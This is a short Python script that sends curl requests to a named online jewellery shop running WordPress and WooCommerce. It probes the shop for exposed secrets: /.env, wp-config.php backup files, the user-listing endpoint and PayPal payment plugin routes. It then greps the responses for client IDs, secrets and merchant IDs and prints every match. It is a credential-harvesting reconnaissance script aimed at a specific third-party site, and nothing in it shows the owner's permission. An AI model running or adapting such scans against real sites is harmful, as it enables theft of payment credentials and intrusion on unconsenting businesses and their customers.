import subprocess,re,json
B="https://www.jewelenvy.ca"
def curl(path,extra=None):
    return subprocess.run(["curl","-sS","-L","-m","25","-A","Mozilla/5.0","-o","-","-w","\nHTTP=%{http_code}",B+path]+(extra or []),capture_output=True,text=True).stdout
for p in ["/wp-json/","/wp-json/woocommerce-paypal-payments/v1/","/?rest_route=/","/.env","/wp-config.php.bak","/wp-config.php~","/wp-json/wp/v2/users","/wp-json/woocommerce/store","/wp-content/plugins/woocommerce-paypal-payments/readme.txt"]:
    r=curl(p); code=re.findall(r'HTTP=(\d+)$',r)
    body=r[:1500]
    print("###",p,"len",len(r),"code",code)
    if re.search(r'client|CLIENT|paypal|secret|SECRET|APP-|merchant',body):
        for ln in body.splitlines():
            if re.search(r'client|secret|paypal|APP-|merchant_id|client_id',ln,re.I): print("  |",ln.strip()[:200])
print("END")
